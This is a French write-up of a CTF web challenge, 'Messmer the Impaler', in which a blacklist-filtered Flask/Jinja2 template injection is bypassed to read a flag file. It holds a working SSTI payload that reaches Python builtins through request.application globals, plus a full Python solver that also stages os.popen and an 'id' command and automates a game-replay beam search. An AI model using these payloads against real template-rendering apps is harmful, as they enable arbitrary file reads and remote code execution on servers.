# Elden Lord: Messmer the Impaler — web (id 112, dynamic)

Messmer the Impaler est un challenge web signé al coach, déployé sur `https://web-elden-lord.challenges.bsides.shellmates.club` avec une archive `dist.zip` contenant l'application Flask. L'énoncé donne le ton :

> Don the armor that does not burn, and stand before Messmer in the Shadow Keep.
> His flame reads aloud what is written before it, yet recoils from every blasphemy.
> Speak a decree pure enough to pass the wards, and sharp enough to bite.

Le service de base est volontairement minimal : un `GET /` de présentation, et un `POST /decree` qui prend un champ `decree`, vérifie une liste de mots interdits, puis rend le texte comme un template Jinja2 avec `request` dans le contexte. Le flag est stocké dans `/srv/flag.txt`, écrit au démarrage depuis la variable d'environnement `MESSMER_FLAG`. Sur le déploiement live, Messmer est intégré au monde *Shadow of the Erdtree* : on n'y accède depuis le Shadow Keep qu'après avoir obtenu la **Berserker Armor** au Furnace, et l'endpoint est exposé via le proxy sous la forme `POST /lands-between/api/messmer/decree`, avec un corps JSON `{"decree": "..."}`. Les paramètres de requête (`?x=...&cmd=...`) sont transmis tels quels au service Flask, ce qui sera décisif pour la suite.

## L'application Flask et ses wards

Le cœur du service tient dans quelques lignes :

```python
env = Environment()

WARDS = [
    "{{", "}}",
    "_", ".", "[", "]", "'", '"', "\\", "~",
    "class", "base", "mro", "subclass", "global", "builtin", "import",
    "os", "popen", "system", "subprocess", "eval", "exec", "open", "read",
    "flag", "config", "self", "lipsum", "cycler", "url", "flashed",
    "getattr", "char", "chr",
]

def warded(s: str):
    low = s.lower()
    return next((w for w in WARDS if w in low), None)

@app.post("/decree")
def decree():
    d = request.values.get("decree", "")
    bad = warded(d)
    if bad is not None:
        return {..., "warded": True, ...}, 400
    ...
    out = env.from_string(d).render(request=request)
    return {"speaker": "Messmer, the Impaler", "flame": out}
```

C'est un SSTI Jinja2 non sandboxé (`Environment()`), mais la blacklist est très large. `{{` et `}}` sont interdits, donc les expressions classiques `{{ ... }}` sont hors jeu. Le underscore, le point, les crochets, les guillemets simples et doubles, l'antislash et le tilde sont bannis : impossible d'écrire directement `__class__`, un accès par point ou par index, ou un littéral de chaîne. S'y ajoutent toute une série de mots sensibles testés en casse insensible : `class`, `base`, `mro`, `subclass`, `global`, `builtin`, `import`, `os`, `popen`, `system`, `subprocess`, `eval`, `exec`, `open`, `read`, `flag`, `config`, `self`, `lipsum`, `cycler`, `url`, `flashed`, `getattr`, `char`, `chr`.

Le point important est que ce contrôle ne porte que sur `decree`. Les paramètres GET (`request.args`) ne passent pas dans `warded()`, et l'objet `request` est disponible dans le contexte du template. Le commentaire présent dans `/srv/app.py` sur le déploiement live, lisible une fois l'exploit obtenu, résume d'ailleurs l'intention : parler via `{% print(...) %}`, faire passer les chaînes interdites par les paramètres GET, fabriquer des chaînes avec `dict|join` ou `dict(...)|list|first`, puis remonter par `|attr` jusqu'à `os.popen` ou `open`.

## Parler sans accolades ni guillemets

Pour afficher quelque chose sans `{{ ... }}`, on peut se rabattre sur les balises d'instruction Jinja2, qui acceptent nativement `{% print(...) %}` :

```jinja2
{% print(7*7) %}
```

Aucun caractère interdit n'apparaît dans `{% set ... %}` ni dans `{% print(...) %}`, on peut donc exécuter des affectations et afficher le résultat.

Reste à fabriquer des chaînes sans guillemets, sans underscore et sans point. Le filtre Jinja `dict(a=0)|list|first` renvoie la chaîne `"a"`, car les clés d'un dictionnaire Python conservent leur ordre d'insertion. On peut donc produire n'importe quel identifiant composé de lettres minuscules et de chiffres sans jamais écrire de littéral :

```jinja2
{% set getstr = dict(get=0)|list|first %}  {# "get" #}
```

Pour les chaînes réellement interdites (`__func__`, `__globals__`, `__builtins__`, `open`, `/srv/flag.txt`, `read`, `strip`, `application`, `args`, `get`...), on les place dans les paramètres GET de la requête :

```text
?m=application&fn=__func__&gl=__globals__&get=get&bi=__builtins__
 &o=open&p=/srv/flag.txt&r=read&s=strip
```

On récupère ensuite la méthode `request.args.get` avec des filtres `|attr` et `dict(...)|list|first` :

```jinja2
{% set G = request|attr(dict(args=0)|list|first)|attr(dict(get=0)|list|first) %}
```

Ici `dict(args=0)|list|first` vaut `"args"` et `dict(get=0)|list|first` vaut `"get"` ; le filtre `|attr` fait un `getattr` dynamique sans que le mot `getattr` apparaisse. `G` est donc la méthode liée `request.args.get`, et un appel `G(dict(m=0)|list|first)` lit le paramètre GET `m`.

La chaîne d'objets classique de Jinja2 s'écrit alors en passant chaque nom par `G(...)` :

```text
request.application        -> méthode liée (Request.application de Werkzeug)
  .__func__                -> fonction Python sous-jacente
  .__globals__             -> dictionnaire global du module (contient __builtins__)
  ['__builtins__']         -> dict des builtins
  ['open']                 -> fonction open
```

Le payload final tient en sept lignes de template, sans un seul élément de `WARDS` :

```jinja2
{% set G=request|attr(dict(args=0)|list|first)|attr(dict(get=0)|list|first) %}
{% set gk=G(dict(get=0)|list|first) %}
{% set gl=request|attr(G(dict(m=0)|list|first))|attr(G(dict(fn=0)|list|first))|attr(G(dict(gl=0)|list|first)) %}
{% set bi=gl|attr(gk)(G(dict(bi=0)|list|first)) %}
{% set op=bi|attr(gk)(G(dict(o=0)|list|first)) %}
{% set raw=op(G(dict(p=0)|list|first))|attr(G(dict(r=0)|list|first))() %}
{% set out=raw|attr(G(dict(s=0)|list|first))() %}
{% print(out) %}
```

Ce payload fait 416 caractères, et un contrôle local par script confirme qu'aucun élément de `WARDS` n'y figure. Testé contre l'application rendue localement avec un fichier factice, il affiche `shellmates{LOCAL_MESSMER_TEST}`. En pratique, `gk` contient `"get"`, `gl` récupère `__globals__`, `bi` récupère `__builtins__`, `op` récupère `open`, `raw` lit `/srv/flag.txt` puis `out` applique `strip()` avant l'affichage par `{% print(out) %}`.

## La Forge, le Shadow Keep et l'armure

Sur le déploiement live, Messmer est protégé par un prérequis : il faut d'abord gagner la **Berserker Armor** au Furnace. On crée pour cela un compte Tarnished et on se connecte pour obtenir un cookie de session. La page `/lands-between/shadow-keep` affiche un terminal « Speak a decree into the flame » qui appelle `POST /lands-between/api/messmer/decree`. Tant que l'armure n'est pas obtenue, le serveur répond :

```json
{"speaker":"Messmer, the Impaler",
 "message":"Mongrel. Iron will not hold against my flame. Win the armor that does not burn, at the Furnace, ere thou standest before me."}
```

Le **Furnace** (`/lands-between/furnace`) est un mini-jeu déterministe : un combat contre un golem en trois phases. Le client et le serveur partagent la même logique `furnace-sim.js` ; le client n'envoie qu'un encodage RLE des touches tenues à chaque tick, accompagné d'un hash d'état. On peut donc rejouer la simulation en Node et lancer une recherche en faisceau (*beam search*) sur les entrées possibles pour trouver une séquence gagnante, puis soumettre le log à `/lands-between/api/furnace/finish`.

Le serveur vérifie aussi le temps réel écoulé : soumettre trop tôt déclenche *« Time ran too fast in the Shadow »*, trop tard *« Time ran too slow in the Shadow »*. Il faut donc attendre `ticks/60 + ~1 s` entre `begin` et `finish`. Les scripts associés sont dans `challenges/web/elden-lord-messmer-the-impaler/` : `furnace-sim.mjs` (copie exacte de la logique serveur), `furnace_solve.mjs` (le solveur beam search, largeur ~160, trois phases, hash final) et l'orchestrateur `solve.py`. Un run réussi produit par exemple `status=won ticks=10771 hash=9afc...`, puis `finish` répond `{"ok":true,"phase":1,"won":1,"armor":true,"ticks":10771,"hp":2}`.

L'orchestrateur enchaîne tout le parcours : création du compte (ou reprise d'une session via `COOKIES_FILE`), marquage de la traversée du voile sur `/lands-between/api/crossing/seen`, appel à `/lands-between/api/furnace/begin` pour récupérer un `seed` et un `runId`, exécution locale de `furnace_solve.mjs`, attente du délai cohérent avec `ticks/60`, soumission à `/furnace/finish`, puis envoi du payload SSTI avec les paramètres GET et récupération du flag dans le champ `flame`.

## L'orchestrateur Python

```python
#!/usr/bin/env python3
"""Elden Lord: Messmer the Impaler (web, id 112) — SSTI Jinja2 avec wards + Furnace.

Sur le déploiement live, Messmer se trouve dans le Shadow Keep (/lands-between).
Pour que le garde accepte de parler au joueur, il faut d'abord avoir gagné la
Berserker Armor au Furnace (mini-jeu déterministe dont le serveur rejoue
furnace-sim.js). Ce solveur :
  1. crée un compte Tarnished (ou réutilise une session via COOKIES_FILE) ;
  2. marque la traversée du voile (/lands-between/api/crossing/seen) ;
  3. appelle /lands-between/api/furnace/begin, calcule une séquence gagnante
     localement avec furnace_solve.mjs (beam search sur furnace-sim.mjs),
     attend ticks/60 (~1.2 s de marge) puis poste /furnace/finish ;
  4. envoie le payload Jinja2 qui contourne la blacklist de l'app Messmer :
     - {{ }} est interdit -> on utilise {% set ... %} et {% print(...) %} ;
     - les chaînes interdites (__, ., 'os', 'open', 'flag', etc.) sont passées
       en paramètres GET et récupérées via request.args.get sans jamais les
       écrire dans le corps `decree` ;
     - request.application.__func__.__globals__.__builtins__['open'] lit
       /srv/flag.txt, puis .strip() et print().
"""
import json
import os
import re
import secrets
import subprocess
import sys
import tempfile
import time
import urllib3
import requests

urllib3.disable_warnings()
BASE = os.environ.get("BASE", "https://web-elden-lord.challenges.bsides.shellmates.club")
HERE = os.path.dirname(os.path.abspath(__file__))


def main():
    s = requests.Session()
    s.verify = False
    s.headers["Connection"] = "close"

    cookies_file = os.environ.get("COOKIES_FILE")
    if cookies_file and os.path.exists(cookies_file):
        s.cookies.update(json.load(open(cookies_file)))
        print(f"[*] Session chargée depuis {cookies_file}")
    else:
        u = "tarn" + secrets.token_hex(4)
        pw = "Password123"
        r = s.post(BASE + "/register", data={"username": u, "email": u + "@x.com", "password": pw}, timeout=20)
        print("[*] Compte créé :", u, r.status_code, r.text[:80])

    # Traversée du voile (best-effort, déjà faite ou requise par /lands-between)
    r = s.post(BASE + "/lands-between/api/crossing/seen", json={}, timeout=20)
    print("[*] crossing/seen :", r.status_code, r.text[:80])

    # --- 1. Furnace : calcul local puis soumission temporisée ---
    res = None
    run_id = None
    t0 = None
    for attempt in range(1, 5):
        t0 = time.time()
        r = s.post(BASE + "/lands-between/api/furnace/begin", json={"phase": 1}, timeout=20)
        print(f"[*] furnace begin (essai {attempt}) :", r.status_code, r.text[:160])
        r.raise_for_status()
        j = r.json()
        seed, run_id = j["seed"], j["runId"]
        outp = os.path.join(tempfile.gettempdir(), f"furnace_{seed}.json")
        proc = subprocess.run(
            ["node", os.path.join(HERE, "furnace_solve.mjs"), str(seed), "160", outp],
            cwd=HERE, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, text=True, timeout=300,
        )
        if not os.path.exists(outp):
            print("[-] furnace_solve n'a pas produit de résultat")
            continue
        res = json.load(open(outp))
        print(f"[*] solveur : {res.get('status')} ticks={res.get('ticks')} ({time.time()-t0:.1f}s)")
        if res.get("status") == "won" and res.get("seed") == seed:
            break
        res = None
    if not res:
        raise SystemExit("[-] Impossible de gagner le Furnace sur les seeds essayés")

    # Le serveur vérifie que le temps réel écoulé est cohérent avec ticks/60.
    target = res["ticks"] / 60.0 + 1.2
    while time.time() - t0 < target:
        time.sleep(min(1.0, target - (time.time() - t0)))
    print(f"[*] Soumission Furnace à {time.time()-t0:.1f}s (cible {target:.1f}s)")
    r = s.post(BASE + "/lands-between/api/furnace/finish",
               json={"runId": run_id, "log": res["log"], "hash": res["hash"]}, timeout=30)
    print("[*] furnace finish :", r.status_code, r.text[:250])
    if not (r.status_code == 200 and r.json().get("ok")):
        raise SystemExit("[-] Le Furnace n'a pas validé le run")

    # --- 2. SSTI Messmer ---
    q = {
        "m": "application",
        "fn": "__func__",
        "gl": "__globals__",
        "get": "get",
        "bi": "__builtins__",
        "imp": "__import__",     # non utilisé ici, mais disponible
        "q": "os",
        "pop": "popen",
        "cmd": "id",
        "o": "open",
        "p": "/srv/flag.txt",
        "r": "read",
        "s": "strip",
    }
    G = "request|attr(dict(args=0)|list|first)|attr(dict(get=0)|list|first)"
    payload = (
        "{% set G=" + G + " %}"
        "{% set gk=G(dict(get=0)|list|first) %}"
        "{% set gl=request|attr(G(dict(m=0)|list|first))|attr(G(dict(fn=0)|list|first))|attr(G(dict(gl=0)|list|first)) %}"
        "{% set bi=gl|attr(gk)(G(dict(bi=0)|list|first)) %}"
        "{% set op=bi|attr(gk)(G(dict(o=0)|list|first)) %}"
        "{% set raw=op(G(dict(p=0)|list|first))|attr(G(dict(r=0)|list|first))() %}"
        "{% set out=raw|attr(G(dict(s=0)|list|first))() %}"
        "{% print(out) %}"
    )
    print(f"[*] Payload SSTI ({len(payload)} caractères, wards contournés via dict(...))")
    r = s.post(BASE + "/lands-between/api/messmer/decree", params=q, json={"decree": payload}, timeout=20)
    print("[*] /decree :", r.status_code, r.text[:500])
    j = r.json()
    flame = j.get("flame", "")
    m = re.search(r"shellmates\{[^}]+\}", flame)
    if not m:
        raise SystemExit("[-] Flag introuvable dans la réponse du flame")
    flag = m.group(0)
    print("[+] FLAG :", flag)
    open(os.path.join(HERE, "messmer_flag.txt"), "w").write(flag + "\n")
    return flag


if __name__ == "__main__":
    main()
```

## Le solveur de la Forge

Le solveur JavaScript travaille directement sur la simulation importée depuis `furnace-sim.mjs`. Il prédit la position verticale de la cible au moment où le projectile arrive (`targetY`), pénalise les projectiles et attaques dangereuses (`danger`), clone l'état complet à chaque tick (`cloneState`), note les états (`score`) et limite les actions à quelques choix utiles : tirer, se déplacer verticalement, éventuellement dasher ou déclencher le super (`actionsFor`). La recherche en faisceau déduplique les états par une signature compacte (`sig`), conserve les meilleurs scores et reconstruit la séquence gagnante par parenté. Le gros fichier `furnace-sim.mjs` (environ 22,7 Ko) n'est pas recopié ici : il faut le placer à côté de `furnace_solve.mjs`, qui l'importe par `import * as F from './furnace-sim.mjs'`.

```javascript
import * as F from './furnace-sim.mjs';
const { IN, T } = F;
const UP=IN.UP, DOWN=IN.DOWN, LEFT=IN.LEFT, SHOOT=IN.SHOOT, DASH=IN.DASH, SUPER=IN.SUPER, EX=IN.EX;

function targetY(s) {
  const phase = s.phaseN;
  const dy = phase === 0 ? -60 : -250;
  // predict boss sway at bolt arrival ~ (1330 - (p.x+100))/30 ticks
  const arrive = Math.max(1, Math.round((F.T.BOSS_X - (s.p.x + 100)) / F.T.BOLT_SPEED));
  const tick = s.tick + arrive;
  const ph = (tick % T.SWAY_T) / T.SWAY_T;
  const tri = ph < 0.5 ? ph * 4 - 1 : 3 - ph * 4;
  let cy = T.BOSS_CY + (s.boss.air ? 0 : s.boss.y) + tri * T.SWAY;
  // if boss currently in jump, ignore prediction
  let y = cy + dy + 30;
  return Math.max(T.Y0, Math.min(T.Y1, y));
}

function danger(s) {
  const p = s.p;
  let pen = 0;
  const b = s.boss;
  // active attack predictions
  if (b.act) {
    const a = b.act;
    const t = a.t - a.tell;
    const by = a.aimY;
    if ((a.kind === 'whirl' || a.kind === 'grab') && t < 0) {
      // it tracks us; after strike we must be out of the band. Encourage being away from current band center near strike?
      const half = a.kind === 'whirl' ? 130 : 100;
      const d = Math.abs(p.y - by);
      // if close to strike and inside band, slight penalty; after strike actual shots handle
      if (a.tell - a.t < 15 && d < half) pen += (half - d) * 2;
    }
    if (a.kind === 'jump' && t >= 0) {
      // landing ring coming
    }
  }
  for (const o of s.shots) {
    if (o.rect) {
      const hw = o.rect[0] / 2, hh = o.rect[1] / 2;
      // approaching leftward or grabbing
      if (o.vx < 0) {
        // vertical clearance needed = hh + PR + margin
        const dy = Math.abs(p.y - o.y) - (hh + T.PR);
        const dx = p.x - o.x; // positive if shot right of us
        if (dx > -hw - 80 && dx < 700) {
          if (dy < 90) pen += (90 - Math.min(dy,90)) * 8;
        }
      } else if (o.vx > 0) {
        const dy = Math.abs(p.y - o.y) - (hh + T.PR);
        const dx = o.x - p.x;
        if (dx > -hw && dx < 500 && dy < 60) pen += (60 - Math.max(dy,0)) * 5;
      }
      // direct rect distance
      const dx = Math.max(o.x - hw - p.x, 0, p.x - (o.x + hw));
      const dy = Math.max(o.y - hh - p.y, 0, p.y - (o.y + hh));
      const d = Math.hypot(dx, dy);
      if (d < 80) pen += (80 - d) * 6;
    } else {
      // circle projectile
      const r = (o.r || 14) + T.PR;
      // predict crossing near player x for non-homing / approximate
      let tca = 0;
      if (o.vx < -0.1) tca = (o.x - p.x) / (-o.vx);
      else if (o.vx > 0.1) tca = (p.x - o.x) / o.vx;
      else tca = 20;
      if (tca >= -2 && tca < 240) {
        const tt = Math.max(0, Math.min(200, tca));
        const py = o.y + o.vy * tt + 0.5 * (o.ay || 0) * tt * tt;
        const px = o.x + o.vx * tt;
        if (Math.abs(px - p.x) < r + 45) {
          const dy = Math.abs(py - p.y);
          if (dy < r + 110) pen += (r + 110 - dy) * (1.0 + 120/(tt+20));
        }
      }
      // direct proximity
      const d = Math.hypot(o.x - p.x, o.y - p.y) - r;
      if (d < 140) pen += (140 - Math.max(d,0)) * (d < 25 ? 15 : 3);
      if (o.kind === 'rock' && o.x < p.x + 300 && o.x > p.x - 500) {
        // predict rough
      }
      if (o.kind === 'fireball' && o.hp > 0) {
        // homing fireballs dangerous; penalize proximity strongly
        const dd = Math.hypot(o.x - p.x, o.y - p.y);
        if (dd < 350) pen += (350 - dd) * 0.25;
      }
    }
  }
  return pen;
}


function cloneState(s) {
  return {
    seed: s.seed, rng: s.rng, tick: s.tick, status: s.status, cause: s.cause, prevIn: s.prevIn, events: [],
    phaseN: s.phaseN, transition: s.transition,
    p: { x: s.p.x, y: s.p.y, hp: s.p.hp, invuln: s.p.invuln, dash: s.p.dash, dashCd: s.p.dashCd, ddx: s.p.ddx, ddy: s.p.ddy, shootT: s.p.shootT, exCd: s.p.exCd, super: s.p.super, face: s.p.face },
    meter: s.meter,
    boss: (() => {
      const b = s.boss, a = b.act;
      return {
        hp: b.hp, hpMax: b.hpMax, y: b.y, air: b.air, flash: b.flash, gap: b.gap, last: b.last, potIn: b.potIn, drizzle: b.drizzle,
        dz: { n: b.dz.n },
        act: a ? { kind: a.kind, t: a.t, tell: a.tell, end: a.end, aimY: a.aimY, variant: a.variant, count: { n: a.count.n }, cols: a.cols ? a.cols.slice() : undefined } : null,
      };
    })(),
    bolts: s.bolts.map(o => ({ x: o.x, y: o.y, dead: o.dead })),
    shells: s.shells.map(o => ({ x: o.x, y: o.y, vx: o.vx, vy: o.vy, pot: o.pot, t: o.t, dead: o.dead })),
    shots: s.shots.map(o => ({ kind: o.kind, x: o.x, y: o.y, vx: o.vx, vy: o.vy, ay: o.ay, r: o.r, rect: o.rect, parry: o.parry, life: o.life, hp: o.hp, home: o.home, dir: o.dir, sp: o.sp, back: o.back, bob: o.bob })),
    warns: s.warns.map(o => ({ x: o.x, t: o.t })),
    dealt: s.dealt, parries: s.parries, hits: s.hits, supers: s.supers, exes: s.exes,
  };
}

function score(s) {
  if (s.status === 'dead') return -1e9 - s.tick;
  let sc = 0;
  sc -= (T.HP - s.p.hp) * 60000;
  sc += s.dealt * 3.0;
  // progress bonus for phase? dealt enough
  sc -= danger(s) * 50;
  // alignment small bonus when boss vulnerable
  if (s.status === 'play' && F.bossVulnerable) {}
  const ty = targetY(s);
  sc -= Math.abs(s.p.y - ty) * 0.15;
  // reward parries/meter a bit
  sc += s.meter * 0.05;
  // being near left edge good
  sc -= (s.p.x - 70) * 0.5;
  return sc;
}

function actionsFor(s) {
  let base = SHOOT;
  if (s.p.x > 70.01) base |= LEFT;
  // if super active, no need move/shoot; keep base without super
  if (s.p.super >= 0) {
    return [0, UP, DOWN, LEFT];
  }
  const list = [];
  const verts = [0, UP, DOWN];
  const superBit = (s.meter >= T.CARD * T.CARDS && s.p.super < 0) ? SUPER : 0;
  // EX when meter enough? let's skip for now or spend only if not close to super
  for (const v of verts) {
    list.push(base | v | superBit);
  }
  // dash press if cd ready and not super active
  if (s.p.dashCd === 0 && s.p.dash < 0) {
    for (const v of verts) list.push(base | v | DASH | superBit);
  }
  return list;
}

function sig(s) {
  return `${s.p.hp}|${Math.round(s.boss.hp)}|${s.phaseN}|${Math.round(s.p.x)}|${Math.round(s.p.y)}|${s.p.dash}|${s.p.dashCd}|${s.p.invuln}|${Math.round(s.meter)}|${s.rng}`;
}

function beamSearch(seed, opts={}) {
  const B = opts.beam || 120;
  let beam = [{ s: F.createSim(1, seed), inputs: [] }];
  const inputs = new Uint8Array(F.MAX_TICKS);
  // store inputs as arrays for simplicity? Too memory heavy with beam. Use base shared? We'll store parent links.
  // Instead each beam state carries a Uint8Array of length MAX_TICKS? 200*18000*120 huge. Use parent linked list.
  // Simpler: beam items {s, hist: Uint8Array copy?} with hist only up to tick; 120*10000=1.2MB fine per beam state? 120 * 10KB =1.2MB, copying each expand costly but okay maybe.
  // use shared prefix via {s, parent, inp} linked; reconstruct at end. But need prune; memory many nodes. Use per-state Uint8Array chunk? Let's use parent links and free? simpler store inputs in array copy only per surviving state? 
  let step = 0;
  while (step < F.MAX_TICKS) {
    const nextMap = new Map();
    let anyWon = null;
    for (const item of beam) {
      const s = item.s;
      if (s.status === 'won') { anyWon = item; break; }
      if (s.status !== 'play') continue;
      const acts = actionsFor(s);
      for (const inp of acts) {
        const ns = cloneState(s);
        F.step(ns, inp);
        if (ns.status === 'dead') continue;
        const sigk = sig(ns);
        const sc = score(ns);
        const prev = nextMap.get(sigk);
        if (!prev || sc > prev.sc) {
          nextMap.set(sigk, { s: ns, sc, parent: item, inp });
        }
        if (ns.status === 'won') { anyWon = { s: ns, sc, parent: item, inp }; }
      }
    }
    if (anyWon) {
      const seq = new Uint8Array(F.MAX_TICKS);
      let node = anyWon, pos = 0; const chain = [];
      while (node && node.parent) { chain.push(node.inp); node = node.parent; }
      chain.reverse();
      for (let i=0;i<chain.length;i++) seq[i]=chain[i]&255;
      return { status:'won', inputs: seq.subarray(0, chain.length), ticks: chain.length, state: anyWon.s };
    }
    if (nextMap.size === 0) {
      return { status:'dead', inputs: new Uint8Array(0), ticks: step };
    }
    beam = [...nextMap.values()].sort((a,b)=>b.sc-a.sc).slice(0,B);
    step++;
    if (step % 1000 === 0) {
      const best = beam[0];
      console.error(`tick ${step} beam=${beam.length} best dealt=${best.s.dealt} hp=${best.s.p.hp} phase=${best.s.phaseN} bossHp=${Math.round(best.s.boss.hp)} y=${best.s.p.y.toFixed(0)} hits=${best.s.hits}`);
    }
  }
  return { status:'timeout', inputs: new Uint8Array(0), ticks: step };
}

if (process.argv[1] && process.argv[1].endsWith('furnace_solve.mjs')) {
  const seed = Number(process.argv[2] || 2900976745);
  const beam = Number(process.argv[3] || 150);
  const outpath = process.argv[4] || 'furnace_result.json';
  console.log('solving seed', seed, 'beam', beam);
  const t0 = Date.now();
  const r = beamSearch(seed, { beam });
  console.log('result', r.status, 'ticks', r.ticks, 'ms', Date.now()-t0);
  const fs = await import('node:fs');
  if (r.status === 'won') {
    const h = F.stateHash(r.state);
    const log = F.encodeInputs(Array.from(r.inputs));
    console.log('hash', h);
    console.log('loglen', log.length);
    fs.writeFileSync(outpath, JSON.stringify({seed,status:'won',ticks:r.ticks,hash:h,log}));
    console.log('saved');
  } else {
    const st = r.state || {};
    console.log('failinfo', {cause:st.cause, phase:st.phaseN, dealt:st.dealt, hits:st.hits, tick:st.tick, bossHp:st.boss && st.boss.hp, y:st.p && st.p.y});
    fs.writeFileSync(outpath, JSON.stringify({seed,status:r.status,ticks:r.ticks,info:{cause:st.cause,phase:st.phaseN,dealt:st.dealt,hits:st.hits}}));
  }
}
```

## Le décret final et le flag

Une fois l'armure obtenue, le Shadow Keep accepte les décrets. On envoie le payload SSTI sur l'endpoint live avec les paramètres GET dans la query string :

```python
q = {
  "m": "application", "fn": "__func__", "gl": "__globals__",
  "get": "get", "bi": "__builtins__", "o": "open",
  "p": "/srv/flag.txt", "r": "read", "s": "strip",
}
r = s.post(
    BASE + "/lands-between/api/messmer/decree",
    params=q,
    json={"decree": PAYLOAD},
)
```

La réponse réelle est :

```json
{"flame":"shellmates{m3ssm3r_th3_1mp4l3rs_fl4m3}","speaker":"Messmer, the Impaler"}
```

Le fichier `/srv/flag.txt` contient bien le même flag, suivi d'un saut de ligne retiré par `strip()`. L'auteur avait aussi laissé dans le pod `/srv/notes.txt` et `/srv/proxy_source.zip` (source du proxy `EldenPortalProxy`) ; la même RCE Jinja2 permet de lire `env`, où l'on retrouve `MESSMER_FLAG=shellmates{m3ssm3r_th3_1mp4l3rs_fl4m3}`, ainsi que `app.py`, ce qui recoupe le flag.

Le flag final est :

```text
shellmates{m3ssm3r_th3_1mp4l3rs_fl4m3}
```
